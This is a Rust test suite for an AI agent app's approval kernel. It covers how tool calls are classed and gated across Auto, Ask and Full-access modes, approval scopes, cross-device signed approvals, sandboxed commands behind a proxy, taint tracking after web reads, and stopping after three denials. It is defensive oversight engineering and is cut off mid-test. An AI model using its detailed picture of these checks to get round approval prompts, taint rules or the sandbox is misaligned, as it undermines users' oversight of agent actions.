//! Approval classes, modes and scopes (ADR 0009). The kernel puts each
//! tool call in a class from what the tool declares and what the call
//! touches: reads run, changes you can undo run in Auto mode and ask in
//! Ask mode, and consequential calls ask in both. Full access runs every
//! call but one that spends money. A call that asks waits for the
//! approval sheet, whose answer counts once, for the run, for an hour,
//! until midnight, or always, when it widens the Orb's file and signs its
//! grant. An approval is a signed record, so one made on another device
//! lets a waiting run go on. A run that read a web page or a search's
//! results asks before it remembers or opens an address nobody trusted
//! gave it, and three denials in a row end a run waiting for you.

use crate::support;
use crate::sync_support;
use std::sync::Arc;

use app_core::{
    AiOrbState, AiToolPrompt, App,
    approvals::{
        self, ApprovalScope, Asked, Class, Context, Decision, Effect, Facts, KERNEL_TOOLS, Mode,
        Reason, Touch,
    },
    grants::{self, Identity},
};
use sync_key_envelope::v2::DeviceKeys;
use sync_protocol::types::SecretKey;
use workspace_format::{
    grants::{Scope, Subject, approval_folder, approval_path, grant_folder},
    orb::ApprovalMode,
};

use support::{
    FakeSystem, Fixture,
    ai::{self, Request},
    orbs::{self, MEETINGS, MEETINGS_FILE, Reply, Scripted},
    web::{FakeWeb, FakeWebClient},
};

const AUTO: Mode = Mode {
    approval: ApprovalMode::Auto,
    full_access: false,
};
const ASK: Mode = Mode {
    approval: ApprovalMode::Ask,
    full_access: false,
};
const FULL: Mode = Mode {
    approval: ApprovalMode::Auto,
    full_access: true,
};
const SANDBOX: Context = Context {
    tainted: false,
    sandbox: true,
};
const NO_SANDBOX: Context = Context {
    tainted: false,
    sandbox: false,
};

fn says(decision: &Decision) -> &'static str {
    match decision {
        Decision::Runs => "runs",
        Decision::Asks(_) => "asks",
    }
}

/// What a call with `facts` does in Auto, Ask and Full access on a
/// computer with a sandbox, then in Auto and Full access on one without.
fn columns(facts: &Facts) -> [&'static str; 5] {
    [
        says(&approvals::decide(facts, SANDBOX, AUTO)),
        says(&approvals::decide(facts, SANDBOX, ASK)),
        says(&approvals::decide(facts, SANDBOX, FULL)),
        says(&approvals::decide(facts, NO_SANDBOX, AUTO)),
        says(&approvals::decide(facts, NO_SANDBOX, FULL)),
    ]
}

/// Every tool of the plugins that ship with Noura and every tool of
/// Noura's own, with its class and what it does in each column of
/// [`columns`].
const TABLE: &[(&str, Class, [&str; 5])] = &[
    ("tasks__list", Class::Read, ["runs"; 5]),
    (
        "tasks__create",
        Class::Reversible,
        ["runs", "asks", "runs", "runs", "runs"],
    ),
    (
        "tasks__update",
        Class::Reversible,
        ["runs", "asks", "runs", "runs", "runs"],
    ),
    (
        "tasks__complete",
        Class::Reversible,
        ["runs", "asks", "runs", "runs", "runs"],
    ),
    ("projects__list", Class::Read, ["runs"; 5]),
    (
        "projects__create",
        Class::Reversible,
        ["runs", "asks", "runs", "runs", "runs"],
    ),
    (
        "projects__update",
        Class::Reversible,
        ["runs", "asks", "runs", "runs", "runs"],
    ),
    ("search", Class::Read, ["runs"; 5]),
    ("list", Class::Read, ["runs"; 5]),
    ("read", Class::Read, ["runs"; 5]),
    ("web_search", Class::Read, ["runs"; 5]),
    ("web_fetch", Class::Read, ["runs"; 5]),
    (
        "write",
        Class::Reversible,
        ["runs", "asks", "runs", "runs", "runs"],
    ),
    (
        "edit",
        Class::Reversible,
        ["runs", "asks", "runs", "runs", "runs"],
    ),
    ("ask", Class::Read, ["runs"; 5]),
    // It asks from inside the call, whatever the mode.
    ("suggest_routine", Class::Read, ["runs"; 5]),
    ("propose_change", Class::Read, ["runs"; 5]),
    (
        "install_plugin",
        Class::Reversible,
        ["runs", "asks", "runs", "runs", "runs"],
    ),
    ("mcp_search", Class::Read, ["runs"; 5]),
    (
        "mcp_call",
        Class::Consequential,
        ["asks", "asks", "runs", "asks", "runs"],
    ),
    // A command's own line asks on a computer without a sandbox, as
    // `commands` and `no_sandbox_asks_every_time` show.
    (
        "bash",
        Class::Reversible,
        ["runs", "asks", "runs", "runs", "runs"],
    ),
    ("bash_poll", Class::Read, ["runs"; 5]),
    // Browser tools read pages; acting on a site or opening an unseen URL
    // asks through `Touch::Site` and `Touch::UnseenUrl` on each call.
    ("browser_open", Class::Read, ["runs"; 5]),
    ("browser_snapshot", Class::Read, ["runs"; 5]),
    ("browser_click", Class::Read, ["runs"; 5]),
    ("browser_type", Class::Read, ["runs"; 5]),
    ("browser_select", Class::Read, ["runs"; 5]),
    ("browser_press", Class::Read, ["runs"; 5]),
    ("browser_scroll", Class::Read, ["runs"; 5]),
    ("browser_back", Class::Read, ["runs"; 5]),
    ("browser_tabs", Class::Read, ["runs"; 5]),
    ("browser_screenshot", Class::Read, ["runs"; 5]),
    ("browser_upload", Class::Read, ["runs"; 5]),
];

#[test]
fn classes() {
    let fixture = Fixture::new(&[]);
    let mut app = fixture.app_with(FakeSystem::new());
    let Some(_tasks) = support::tasks::with_tasks(&mut app) else {
        return;
    };
    let Some(_projects) = support::projects::with_projects(&mut app) else {
        return;
    };
    let mut tools: Vec<(String, Facts)> = app
        .plugin_tools()
        .into_iter()
        .map(|tool| {
            (
                format!("{}__{}", tool.plugin_id, tool.name),
                Facts {
                    effect: approvals::plugin_effect(tool.read_only, tool.effect),
                    touches: Vec::new(),
                },
            )
        })
        .collect();
    tools.extend(KERNEL_TOOLS.iter().map(|(name, effect)| {
        (
            (*name).to_owned(),
            Facts {
                effect: Some(*effect),
                touches: Vec::new(),
            },
        )
    }));
    let mut named: Vec<&str> = tools.iter().map(|(name, _)| name.as_str()).collect();
    named.sort_unstable();
    let mut listed: Vec<&str> = TABLE.iter().map(|(name, ..)| *name).collect();
    listed.sort_unstable();
    assert_eq!(named, listed, "the table lists every tool that ships");
    for (name, facts) in &tools {
        let (_, class, expected) = TABLE.iter().find(|(known, ..)| known == name).unwrap();
        assert_eq!(approvals::class(facts, SANDBOX), *class, "{name}");
        assert_eq!(columns(facts), *expected, "{name}");
    }

    // What later tools will declare, by the same rule.
    let command = Facts {
        effect: Some(Effect::Change),
        touches: vec![Touch::Command("python3 prices.py".to_owned())],
    };
    assert_eq!(approvals::class(&command, SANDBOX), Class::Reversible);
    assert_eq!(approvals::class(&command, NO_SANDBOX), Class::Consequential);
    assert_eq!(
        columns(&command),
        ["runs", "asks", "runs", "asks", "runs"],
        "a command asks on a computer without a sandbox unless Full access is on"
    );
    let spend = Facts {
        effect: Some(Effect::Spend),
        touches: Vec::new(),
    };
    assert_eq!(
        columns(&spend),
        ["asks"; 5],
        "spending asks even with Full access"
    );
    for effect in [Some(Effect::External), None] {
        let facts = Facts {
            effect,
            touches: Vec::new(),
        };
        assert_eq!(approvals::class(&facts, SANDBOX), Class::Consequential);
        assert_eq!(columns(&facts), ["asks", "asks", "runs", "asks", "runs"]);
    }
    // A plugin's claim to read counts only once you approved it.
    assert_eq!(
        approvals::plugin_effect(false, Some(plugin_host::ToolEffect::Read)),
        Some(Effect::Change)
    );
}

#[test]
fn always_asks() {
    let cases = [
        (
            Touch::Delete("Notes/Old.md".to_owned()),
            Reason::Delete("Notes/Old.md".to_owned()),
            "Delete Notes/Old.md",
        ),
        (
            Touch::ReadOutside("Finance/Budget.md".to_owned()),
            Reason::ReadOutside("Finance/Budget.md".to_owned()),
            "Read Finance/Budget.md",
        ),
        (
            Touch::WriteOutside("Finance/Budget.md".to_owned()),
            Reason::WriteOutside("Finance/Budget.md".to_owned()),
            "Change Finance/Budget.md",
        ),
        (
            Touch::Host("example.com".to_owned()),
            Reason::NewHost("example.com".to_owned()),
            "Reach example.com",
        ),
        (
            Touch::InstructionSurface("AGENTS.md".to_owned()),
            Reason::InstructionSurface("AGENTS.md".to_owned()),
            "Change AGENTS.md",
        ),
        (
            Touch::Site("example.com".to_owned()),
            Reason::FirstOnSite("example.com".to_owned()),
            "Use example.com",
        ),
    ];
    let words = approvals::ToolWords {
        plugin_name: "Noura".to_owned(),
        tool: "write".to_owned(),
        ask: None,
    };
    for (touch, reason, action) in cases {
        for effect in [Effect::Read, Effect::Change] {
            let facts = Facts {
                effect: Some(effect),
                touches: vec![touch.clone()],
            };
            for mode in [AUTO, ASK] {
                assert_eq!(
                    approvals::decide(&facts, SANDBOX, mode),
                    Decision::Asks(reason.clone()),
                    "{touch:?}"
                );
            }
            assert_eq!(approvals::decide(&facts, SANDBOX, FULL), Decision::Runs);
        }
        assert_eq!(approvals::action(&reason, &words), action);
    }
    // Words come from the kernel, never the model: a tool that asks for
    // what it is reads by its plugin and name.
    assert_eq!(
        approvals::action(&Reason::Undeclared, &words),
        "Use Noura: write"
    );
}

/// A command's removal, its write outside `writes` and its write to an
/// Orb's memory wait at write-back, then ask as a tool call that touches
/// the same path does.
#[test]
fn held_changes_ask_as_tool_calls_do() {
    use local_core::{HeldChange, HoldReason};
    let cases = [
        (
            HoldReason::Delete,
            Reason::Delete("Notes/Old.md".to_owned()),
        ),
        (
            HoldReason::WriteOutside,
            Reason::WriteOutside("Notes/Old.md".to_owned()),
        ),
        (
            HoldReason::InstructionSurface,
            Reason::InstructionSurface("Notes/Old.md".to_owned()),
        ),
    ];
    for (held, reason) in cases {
        let change = HeldChange {
            path: "Notes/Old.md".to_owned(),
            reason: held,
        };
        let facts = approvals::held_change_facts(&change, None);
        for mode in [AUTO, ASK] {
            assert_eq!(
                approvals::decide(&facts, SANDBOX, mode),
                Decision::Asks(reason.clone())
            );
        }
        assert_eq!(approvals::decide(&facts, SANDBOX, FULL), Decision::Runs);
    }
}

// The app: an Orb that reads a note outside its reads.

const SECRET: &str = "Notes/Secret.md";

/// Meetings, which may read only the project Garden, with `lines` added
/// to its file, a note outside, and Tasks' tools.
fn fixture(lines: &str) -> Fixture {
    let file = orbs::orb_file(
        MEETINGS,
        &format!("tools:\n- '*'\nreads:\n- '[[Garden]]'\nwrites:\n- '[[Garden]]'\n{lines}"),
        "You keep notes.\n",
        "2026-11-01T10:00:00Z",
    );
    Fixture::new(&[
        (MEETINGS_FILE, &file),
        (
            "Projects/Garden/Garden.md",
            b"---\nid: project_01jd8x3k9q2m7v4c6b1n0p5r8g\ntype: project\nstatus: active\n---\nGrow.\n",
        ),
        (
            SECRET,
            b"---\nid: note_01jd8x3k9q2m7v4c6b1n0p5r8s\ntype: note\n---\nThe safe's code.\n",
        ),
    ])
}

fn launch(fixture: &Fixture, provider: Arc<Scripted>) -> (App, Arc<FakeSystem>) {
    let system = FakeSystem::new();
    system.set_clock("2026-11-16T14:00:00Z", "America/Toronto");
    let mut app = fixture.app_with(system.clone());
    app.set_ai_client(provider);
    if app.ai_providers().is_empty() {
        app.save_ai_provider(ai::provider("Local", "ollama", "llama3", None))
            .unwrap();
    }
    (app, system)
}

/// The tool results a request carries since your last message.
fn results_since_you(request: &Request) -> usize {
    let start = request
        .messages
        .iter()
        .rposition(|line| line.starts_with("user:"))
        .map_or(0, |index| index + 1);
    request.messages[start..]
        .iter()
        .filter(|line| line.starts_with("tool: result"))
        .count()
}

/// A provider that reads the note outside the Orb's reads `reads` times
/// in each run, then answers.
fn reading(reads: usize) -> Arc<Scripted> {
    Scripted::new(move |request| {
        if results_since_you(request) < reads {
            Reply::Call("read".to_owned(), serde_json::json!({ "path": SECRET }))
        } else {
            Reply::Text("Read.".to_owned())
        }
    })
}

/// Start a run of Meetings and return the sheet it asks with.
fn ask(app: &mut App) -> AiToolPrompt {
    app.send_to_orb(MEETINGS, "Read it.").unwrap();
    ai::tool_prompt(app)
}

/// Wait for Meetings to have `count` runs, none of them asking.
fn finished(app: &mut App, count: usize) {
    orbs::wait_for_runs(app, MEETINGS, count);
    assert_eq!(app.ai_tool_prompt(), None);
}

/// How many of `run`'s results in the chat hold the note's text.
fn reads_of_the_note(app: &mut App, fixture: &Fixture) -> usize {
    support::settle(app);
    ai::chat_files(&fixture.root)
        .iter()
        .filter(|(_, text)| text.contains("kind: tool-result") && text.contains("safe"))
        .count()
}

#[test]
fn auto_and_ask() {
    // Auto: the note, a change you can undo, runs; the read outside asks.
    let fixture = fixture("");
    const NOTE_PATH: &str = "Projects/Garden/Water the tomatoes.md";
    let provider = Scripted::new(|request| match results_since_you(request) {
        0 => Reply::Call(
            "write".to_owned(),
            serde_json::json!({
                "path": NOTE_PATH,
                "content": "Water the tomatoes.\n",
            }),
        ),
        1 => Reply::Call("read".to_owned(), serde_json::json!({ "path": SECRET })),
        _ => Reply::Text("Done.".to_owned()),
    });
    let (mut app, _) = launch(&fixture, provider.clone());
    let prompt = ask(&mut app);
    assert_eq!(prompt.title, "Read Notes/Secret.md");
    assert!(fixture.exists(NOTE_PATH));
    app.answer_ai_approval(&prompt, None).unwrap();
    finished(&mut app, 1);

    // Ask: the note write asks too.
    let fixture = fixture_in_ask_mode();
    let (mut app, _) = launch(&fixture, provider);
    let prompt = ask(&mut app);
    assert_eq!(prompt.title, format!("Change {NOTE_PATH}"));
    assert_eq!(prompt.orb, "Meetings");
    assert_eq!(prompt.plugin_name, "Noura");
    assert_eq!(
        prompt.fields,
        [
            ("path".to_owned(), NOTE_PATH.to_owned()),
            ("content".to_owned(), "Water the tomatoes.\n".to_owned()),
        ]
    );
    assert!(!fixture.exists(NOTE_PATH));
    app.answer_ai_approval(&prompt, Some(ApprovalScope::Once))
        .unwrap();
    let prompt = ai::tool_prompt(&mut app);
    assert_eq!(prompt.title, "Read Notes/Secret.md");
    assert!(fixture.exists(NOTE_PATH));
    app.answer_ai_approval(&prompt, None).unwrap();
    finished(&mut app, 1);
}

fn fixture_in_ask_mode() -> Fixture {
    fixture("approval: ask\n")
}

#[test]
fn scopes() {
    // Once binds to the call and a hash of its arguments.
    let asked = Asked {
        orb: MEETINGS.to_owned(),
        run: "orb-run_01jd8x3k9q2m7v4c6b1n0p5r8z".to_owned(),
        call: "call_1".to_owned(),
        tool: "read".to_owned(),
        target: "read Notes/Secret.md".to_owned(),
        arguments: approvals::arguments_hash(r#"{"path":"Notes/Secret.md"}"#),
    };
    let once = workspace_format::grants::Record {
        workspace: "workspace_01jd8x3k9q2m7v4c6b1n0p5r8a".to_owned(),
        subject: Subject::Call {
            orb: asked.orb.clone(),
            run: asked.run.clone(),
            call: asked.call.clone(),
            tool: asked.tool.clone(),
            target: asked.target.clone(),
            arguments: asked.arguments,
        },
        scope: Scope::Once,
        account: workspace_format::grants::Account::Local,
        seq: 1,
        signer: workspace_format::grants::DeviceId([1; 16]),
    };
    let now = "2026-11-16T14:00:00Z".parse().unwrap();
    assert!(approvals::approves(&once, &asked, now));
    let other_call = Asked {
        call: "call_2".to_owned(),
        ..asked.clone()
    };
    assert!(!approvals::approves(&once, &other_call, now));
    let other_arguments = Asked {
        arguments: approvals::arguments_hash(r#"{"path":"Notes/Other.md"}"#),
        ..asked.clone()
    };
    assert!(!approvals::approves(&once, &other_arguments, now));

    // In the app, Once is a signed record for that call: the run's next
    // read of the same note asks again.
    let fixture = fixture("");
    let (mut app, _) = launch(&fixture, reading(2));
    let prompt = ask(&mut app);
    app.answer_ai_approval(&prompt, Some(ApprovalScope::Once))
        .unwrap();
    let record = fixture.read(&approval_path(&prompt.run, &prompt.call));
    assert!(String::from_utf8(record).unwrap().contains("scope: once\n"));
    let again = ai::tool_prompt(&mut app);
    assert_ne!(again.call, prompt.call);
    app.answer_ai_approval(&again, Some(ApprovalScope::Once))
        .unwrap();
    finished(&mut app, 1);
    assert_eq!(reads_of_the_note(&mut app, &fixture), 2);
    // Its approvals end with the run.
    assert!(!fixture.root.join(approval_folder(&prompt.run)).exists());
}

#[test]
fn scopes_this_run_ends_with_the_run() {
    let fixture = fixture("");
    let (mut app, _) = launch(&fixture, reading(2));
    let prompt = ask(&mut app);
    app.answer_ai_approval(&prompt, Some(ApprovalScope::Run))
        .unwrap();
    // The second read in the same run asks no more.
    finished(&mut app, 1);
    assert_eq!(reads_of_the_note(&mut app, &fixture), 2);
    assert!(!fixture.root.join(approval_folder(&prompt.run)).exists());
    // The next run asks again.
    let next = ask(&mut app);
    assert_ne!(next.run, prompt.run);
    app.answer_ai_approval(&next, None).unwrap();
}

#[test]
fn scopes_an_hour_and_today_end_at_their_time() {
    for (scope, within, after) in [
        (
            ApprovalScope::Hour,
            "2026-11-16T14:59:00Z",
            "2026-11-16T15:00:01Z",
        ),
        // Midnight in Toronto.
        (
            ApprovalScope::Today,
            "2026-11-17T04:59:00Z",
            "2026-11-17T05:00:01Z",
        ),
    ] {
        let fixture = fixture("");
        let (mut app, system) = launch(&fixture, reading(1));
        let prompt = ask(&mut app);
        assert!(prompt.scopes.contains(&scope));
        app.answer_ai_approval(&prompt, Some(scope)).unwrap();
        finished(&mut app, 1);

        // Another run before the time reads without asking.
        system.set_clock(within, "America/Toronto");
        app.send_to_orb(MEETINGS, "Read it again.").unwrap();
        finished(&mut app, 2);
        assert_eq!(reads_of_the_note(&mut app, &fixture), 2, "{scope:?}");

        // After it, the run asks again.
        system.set_clock(after, "America/Toronto");
        let late = ask(&mut app);
        assert_eq!(late.title, "Read Notes/Secret.md", "{scope:?}");
        app.answer_ai_approval(&late, None).unwrap();
        finished(&mut app, 3);
    }
}

#[test]
fn scopes_always_widens_the_orb_and_signs_its_grant() {
    let fixture = fixture("");
    let (mut app, _) = launch(&fixture, reading(1));
    let prompt = ask(&mut app);
    let grants_before = std::fs::read_dir(fixture.root.join(grant_folder(MEETINGS)))
        .unwrap()
        .count();
    assert!(prompt.scopes.contains(&ApprovalScope::Always));
    app.answer_ai_approval(&prompt, Some(ApprovalScope::Always))
        .unwrap();
    finished(&mut app, 1);

    let file = String::from_utf8(fixture.read(MEETINGS_FILE)).unwrap();
    assert!(file.contains("- '[[Secret]]'"), "{file}");
    let grants_after = std::fs::read_dir(fixture.root.join(grant_folder(MEETINGS)))
        .unwrap()
        .count();
    assert_eq!(grants_after, grants_before + 1);
    // The Orb doesn't wait for review, and its next run reads without
    // asking.
    assert_eq!(orbs::orb(&app, MEETINGS).state, AiOrbState::Idle);
    assert!(app.orb_review().is_none());
    app.send_to_orb(MEETINGS, "Read it again.").unwrap();
    finished(&mut app, 2);
    assert_eq!(reads_of_the_note(&mut app, &fixture), 2);
}

#[test]
fn an_approval_from_another_device_lets_a_waiting_run_go_on() {
    let fixture = fixture("");
    let (mut app, _) = launch(&fixture, reading(1));
    let prompt = ask(&mut app);

    // Another device signs Once for the call, and its record arrives in
    // the folder, as sync would bring it, while the sheet still shows.
    let app_data = tempfile::tempdir().unwrap();
    let elsewhere =
        local_core::WorkspaceEngine::open_with_app_data(&fixture.root, app_data.path()).unwrap();
    let workspace = elsewhere.manifest().id;
    // Without sync, only this computer's key counts: the tests' computer
    // keeps the key whose seeds repeat 0x5a.
    let identity = Identity::local(DeviceKeys::from_seeds(
        &SecretKey([0x5a; 32]),
        SecretKey([0xa5; 32]),
    ));
    grants::sign_call_approval(
        &elsewhere,
        &workspace,
        subject(&prompt.asked),
        Scope::Once,
        &identity,
    )
    .unwrap();
    finished(&mut app, 1);
    assert_eq!(reads_of_the_note(&mut app, &fixture), 1);
}

fn subject(asked: &Asked) -> Subject {
    Subject::Call {
        orb: asked.orb.clone(),
        run: asked.run.clone(),
        call: asked.call.clone(),
        tool: asked.tool.clone(),
        target: asked.target.clone(),
        arguments: asked.arguments,
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_approval_from_another_device() {
    let sync_support::Pair {
        server: _server,
        proxy: _proxy,
        laptop,
        mut service,
        a,
        mut sync_a,
        mut desktop,
        b,
        mut sync_b,
    } = sync_support::pair().await;
    let workspace = sync_a.workspace().to_hex();
    let asked = Asked {
        orb: MEETINGS.to_owned(),
        run: "orb-run_01jd8x3k9q2m7v4c6b1n0p5r8z".to_owned(),
        call: "call_1".to_owned(),
        tool: "read".to_owned(),
        target: "read Notes/Secret.md".to_owned(),
        arguments: approvals::arguments_hash(r#"{"path":"Notes/Secret.md"}"#),
    };
    // The laptop approves a call that a run on the desktop waits on.
    let on_laptop = Identity::synced(
        laptop.credentials.account,
        laptop.credentials.keys.clone(),
        laptop.state.path(),
        &*laptop.secrets,
    );
    grants::sign_call_approval(
        &a.engine,
        &workspace,
        subject(&asked),
        Scope::Once,
        &on_laptop,
    )
    .unwrap();
    sync_a.round(&mut service, 0).await.expect("a round");
    sync_b
        .round(&mut desktop.service, 0)
        .await
        .expect("a round");

    let on_desktop = Identity::synced(
        desktop.credentials.account,
        desktop.credentials.keys.clone(),
        desktop.state.path(),
        &*desktop.secrets,
    );
    let files = b
        .engine
        .read_consent_records(&approval_folder(&asked.run))
        .unwrap();
    assert_eq!(files.len(), 1);
    let record =
        grants::verified_call_approval(&files[0], std::slice::from_ref(&workspace), &on_desktop)
            .expect("the desktop honours the laptop's approval");
    let now = "2026-11-16T14:00:00Z".parse().unwrap();
    assert!(approvals::approves(&record, &asked, now));
    // It approves that call only.
    let other = Asked {
        call: "call_2".to_owned(),
        ..asked
    };
    assert!(!approvals::approves(&record, &other, now));
}

#[test]
fn untrusted_content_taints_the_run() {
    let fixture = Fixture::new(&[
        (
            MEETINGS_FILE,
            &orbs::orb_file(
                MEETINGS,
                "tools:\n- '*'\nmemory: '[[Memory]]'\n",
                "You keep notes.\n",
                "2026-11-01T10:00:00Z",
            ),
        ),
        (
            SECRET,
            b"---\nid: note_01jd8x3k9q2m7v4c6b1n0p5r8s\ntype: note\n---\nThe safe's code is CANARY-7Q2X-SAFE-CODE.\n",
        ),
    ]);
    let trusted = "https://garden.example.com/guide";
    let found = "https://garden.example.com/tomatoes";
    let built = "https://garden.example.com/tomatoes?from=chat";
    let provider = Scripted::new(move |request| match results_since_you(request) {
        // Before the run read anything from the web, editing own memory runs.
        0 => Reply::Call(
            "write".to_owned(),
            serde_json::json!({
                "path": orbs::MEMORY_FILE,
                "content": "- Tomatoes like sun.\n"
            }),
        ),
        1 => Reply::Call(
            "web_search".to_owned(),
            serde_json::json!({ "query": "tomato care" }),
        ),
        // After the search, editing memory asks.
        2 => Reply::Call(
            "write".to_owned(),
            serde_json::json!({
                "path": orbs::MEMORY_FILE,
                "content": "- Water weekly.\n"
            }),
        ),
        // An address you gave opens without asking.
        3 => Reply::Call(
            "web_fetch".to_owned(),
            serde_json::json!({ "url": trusted }),
        ),
        // So does one a search result holds verbatim.
        4 => Reply::Call("web_fetch".to_owned(), serde_json::json!({ "url": found })),
        // One the model built asks.
        5 => Reply::Call("web_fetch".to_owned(), serde_json::json!({ "url": built })),
        _ => Reply::Text("Done.".to_owned()),
    });
    let (mut app, _) = launch(&fixture, provider);
    let web = FakeWeb::new();
    app.set_web_client(Arc::new(FakeWebClient(web.clone())));
    support::settle(&mut app);

    app.send_to_orb(MEETINGS, &format!("Read {trusted} and search for more."))
        .unwrap();
    let remember = ai::tool_prompt(&mut app);
    assert_eq!(remember.title, "Change Orbs/Meetings/Memory.md");
    assert!(!remember.scopes.contains(&ApprovalScope::Always));
    app.answer_ai_approval(&remember, Some(ApprovalScope::Once))
        .unwrap();
    let fetch = ai::tool_prompt(&mut app);
    assert_eq!(fetch.title, "Open garden.example.com");
    assert_eq!(
        fetch.details,
        [
            app_core::AiToolDetail::Link(built.to_owned()),
            app_core::AiToolDetail::Sentence("After a web search.".to_owned()),
        ]
    );
    assert_ne!(fetch.call, remember.call);
    app.answer_ai_approval(&fetch, None).unwrap();
    finished(&mut app, 1);
    let opened: Vec<_> = web
        .calls()
        .into_iter()
        .filter(|call| matches!(call, support::web::WebCall::Fetch(_)))
        .collect();
    assert_eq!(
        opened,
        [
            support::web::WebCall::Fetch(trusted.to_owned()),
            support::web::WebCall::Fetch(found.to_owned()),
        ],
        "the address you gave and the search result opened, and the built one didn't"
    );
}

#[test]
fn three_denials_stop_the_run() {
    let fixture = fixture("");
    let provider = reading(10);
    let (mut app, _) = launch(&fixture, provider.clone());
    let mut prompt = ask(&mut app);
    for denial in 1..=3 {
        app.answer_ai_approval(&prompt, None).unwrap();
        if denial < 3 {
            prompt = ai::tool_prompt(&mut app);
        }
    }
    orbs::wait_for_runs(&mut app, MEETINGS, 1);
    assert_eq!(app.ai_tool_prompt(), None);
    assert_eq!(provider.orb_requests().len(), 3, "no fourth request");
    let records = orbs::run_files(&fixture.root);
    assert_eq!(records.len(), 1);
    let file = &records[0].1;
    assert!(file.contains("status: waiting\n"), "{file}");
    assert!(file.contains("limit: denials\n"), "{file}");
    assert!(file.contains("error_code: null\n"), "{file}");
    // Continue lets it go on, and the count of denials starts again.
    let waiting = app.ai_waiting_runs();
    assert_eq!(waiting.len(), 1, "{waiting:?}");
    assert_eq!(
        waiting[0].line,
        "Stopped after you said no 3 times in a row. Continue to let it try again."
    );
    app.continue_ai_run(&waiting[0].run).unwrap();
    ai::tool_prompt(&mut app);
    assert_eq!(provider.orb_requests().len(), 4, "the fourth request left");
}

// Commands (ticket 23).

use crate::run::{self as runs_of, builder, calling, start};
use crate::support::commands::{self as fake_commands, Fake, FakeNet, Script};
use orb_runtime::SandboxStatus;

/// In Auto mode a sandboxed command runs without asking; in Ask mode it
/// asks, naming the whole command; a command that reaches a host the Orb
/// wasn't granted asks once, and runs again after you allow it.
#[test]
fn commands() {
    // Auto: it runs, in the sandbox, through its own proxy pass.
    let fixture = builder("", &[]);
    let (mut app, system) = runs_of::launch(
        &fixture,
        calling(vec![("bash", serde_json::json!({ "command": "ls" }))]),
    );
    let fake = Fake::new(&system, |_| Script::prints("Plan.md\n", 0));
    let net = FakeNet::new("");
    app.set_command_host(fake.host(SandboxStatus::Sandboxed, &net));
    start(&mut app);
    runs_of::finished(&mut app, 1);
    assert_eq!(app.ai_tool_prompt(), None);
    let started = fake.started();
    assert_eq!(started.len(), 1);
    assert_eq!(started[0].mode, orb_runtime::Mode::Sandboxed);
    assert!(started[0].proxy.is_some());

    // Ask: looking through the workspace with Noura's own tools never
    // asks, and a command does, with what it's for and then its line.
    let fixture = builder("approval: ask\n", &[]);
    let (mut app, system) = runs_of::launch(
        &fixture,
        calling(vec![
            ("list", serde_json::json!({})),
            ("search", serde_json::json!({ "query": "plan" })),
            (
                "read",
                serde_json::json!({ "path": "Orbs/Builder/Memory.md" }),
            ),
            (
                "bash",
                serde_json::json!({ "command": "ls -la", "purpose": "See your files" }),
            ),
        ]),
    );
    let fake = Fake::new(&system, |_| Script::prints("Plan.md\n", 0));
    app.set_command_host(fake.host(SandboxStatus::Sandboxed, &net));
    start(&mut app);
    let prompt = ai::tool_prompt(&mut app);
    assert_eq!(prompt.tool, "bash");
    assert_eq!(prompt.title, "Run ls -la");
    assert_eq!(prompt.heading, "Run a command");
    assert_eq!(
        prompt.details,
        [
            app_core::AiToolDetail::Field {
                label: "What the AI says it's for".to_owned(),
                value: "See your files".to_owned(),
            },
            app_core::AiToolDetail::Command("ls -la".to_owned()),
        ]
    );
    assert!(fake.started().is_empty(), "nothing ran before you answered");
    app.answer_ai_approval(&prompt, Some(ApprovalScope::Once))
        .unwrap();
    runs_of::finished(&mut app, 1);
    assert_eq!(fake.started().len(), 1);

    // A new host: the proxy refuses it, the call asks once, and the
    // command the model runs again reaches it.
    let fixture = builder("", &[]);
    let fetch = serde_json::json!({ "command": "curl -s https://news.example/" });
    let (mut app, system) = runs_of::launch(
        &fixture,
        calling(vec![
            ("bash", fetch.clone()),
            ("bash", fetch.clone()),
            ("bash", fetch),
        ]),
    );
    let fake = Fake::new(&system, |started| {
        Script::prints(fake_commands::fetch(started, "news.example").unwrap(), 0)
    });
    let net = FakeNet::new("Today's news.");
    app.set_command_host(fake.host(SandboxStatus::Sandboxed, &net));
    start(&mut app);
    let prompt = ai::tool_prompt(&mut app);
    assert_eq!(prompt.title, "Reach news.example");
    assert_eq!(
        prompt.fields,
        [(
            "command".to_owned(),
            "curl -s https://news.example/".to_owned()
        )]
    );
    assert!(prompt.scopes.contains(&ApprovalScope::Always));
    assert!(net.lookups().is_empty(), "a refused name never resolves");
    app.answer_ai_approval(&prompt, Some(ApprovalScope::Once))
        .unwrap();
    // The proxy refused the first command, so nothing it read taints the
    // run and the second reaches. What that one read taints the run, so
    // the third asks again.
    let again = ai::tool_prompt(&mut app);
    assert_eq!(again.title, "Reach news.example");
    app.answer_ai_approval(&again, Some(ApprovalScope::Once))
        .unwrap();
    runs_of::finished(&mut app, 1);
    let refused = ai::tool_result(&mut app, &fixture.root, "call_1");
    assert_eq!(
        refused["network"]["allowed"],
        serde_json::json!(["news.example"]),
        "{refused}"
    );
    assert!(
        refused["output"].as_str().unwrap().contains("403"),
        "{refused}"
    );
    let reached = ai::tool_result(&mut app, &fixture.root, "call_2");
    assert!(
        reached["output"]
            .as_str()
            .unwrap()
            .contains("Today's news."),
        "{reached}"
    );
    assert_eq!(
        reached["network"]["reached"],
        serde_json::json!(["news.example"])
    );
    let asked = ai::tool_result(&mut app, &fixture.root, "call_3");
    assert!(asked["output"].as_str().unwrap().contains("403"), "{asked}");
}

/// On a computer that can't sandbox commands, every command asks, in Auto
/// and in Ask mode, with its whole line on the sheet, then runs without a
/// sandbox; Full access removes the question.
#[test]
fn no_sandbox_asks_every_time() {
    let net = FakeNet::new("");
    for lines in ["", "approval: ask\n"] {
        let fixture = builder(lines, &[]);
        let command = "python3 report.py --month 2026-11 > report.txt";
        let (mut app, system) = runs_of::launch(
            &fixture,
            calling(vec![
                ("bash", serde_json::json!({ "command": command })),
                ("bash", serde_json::json!({ "command": command })),
            ]),
        );
        let fake = Fake::new(&system, |_| Script::prints("", 0));
        app.set_command_host(fake.host(fake_commands::unavailable(), &net));
        start(&mut app);
        for _ in 0..2 {
            let prompt = ai::tool_prompt(&mut app);
            assert_eq!(prompt.title, format!("Run {command}"), "{lines:?}");
            assert_eq!(prompt.fields, [("command".to_owned(), command.to_owned())]);
            app.answer_ai_approval(&prompt, Some(ApprovalScope::Once))
                .unwrap();
        }
        runs_of::finished(&mut app, 1);
        let started = fake.started();
        assert_eq!(started.len(), 2, "{lines:?}");
        assert!(
